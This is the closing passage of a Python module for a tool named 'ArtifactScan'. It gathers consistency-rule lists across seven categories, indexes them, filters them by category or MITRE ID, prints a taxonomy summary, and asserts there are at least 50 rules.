# ══════════════════════════════════════════════════════════════════════════════

ALL_RULES = (
    ATTRIBUTE_RULES +
    TEMPORAL_RULES +
    RELATIONAL_RULES +
    STATISTICAL_RULES +
    SEQUENTIAL_RULES +
    DYNAMIC_RULES +
    BEHAVIORAL_RULES
)

# Index by rule_id for fast lookup
RULE_INDEX = {r.rule_id: r for r in ALL_RULES}

# Category counts
CATEGORY_COUNTS = {
    "ATTRIBUTE":   len(ATTRIBUTE_RULES),
    "TEMPORAL":    len(TEMPORAL_RULES),
    "RELATIONAL":  len(RELATIONAL_RULES),
    "STATISTICAL": len(STATISTICAL_RULES),
    "SEQUENTIAL":  len(SEQUENTIAL_RULES),
    "DYNAMIC":     len(DYNAMIC_RULES),
    "BEHAVIORAL":  len(BEHAVIORAL_RULES),
    "TOTAL":       len(ALL_RULES),
}


def print_taxonomy_summary():
    print("\nArtifactScan Consistency Rule Taxonomy")
    print(f"{'='*50}")
    for cat, count in CATEGORY_COUNTS.items():
        if cat != "TOTAL":
            print(f"  {cat:<15} {count:>3} rules")
    print(f"  {'─'*20}")
    print(f"  {'TOTAL':<15} {CATEGORY_COUNTS['TOTAL']:>3} rules")
    print()
    for rule in ALL_RULES:
        impl = "✓ implemented" if "new" not in rule.implemented_as else "→ new rule"
        print(f"  [{rule.rule_id}] {rule.name:<45} conf={rule.confidence:.2f}  {impl}")


def get_rules_by_category(category: str) -> list[ConsistencyRule]:
    return [r for r in ALL_RULES if r.category == category]


def get_rules_by_mitre(mitre_id: str) -> list[ConsistencyRule]:
    return [r for r in ALL_RULES if r.mitre_id == mitre_id]


def export_taxonomy_dict() -> list[dict]:
    return [asdict(r) for r in ALL_RULES]


if __name__ == "__main__":
    print_taxonomy_summary()
    print(f"\nTotal rules: {CATEGORY_COUNTS['TOTAL']} (target: 50+)")
    assert CATEGORY_COUNTS['TOTAL'] >= 50, f"Need 50+ rules, have {CATEGORY_COUNTS['TOTAL']}"
    print("✓ Target of 50+ rules achieved")
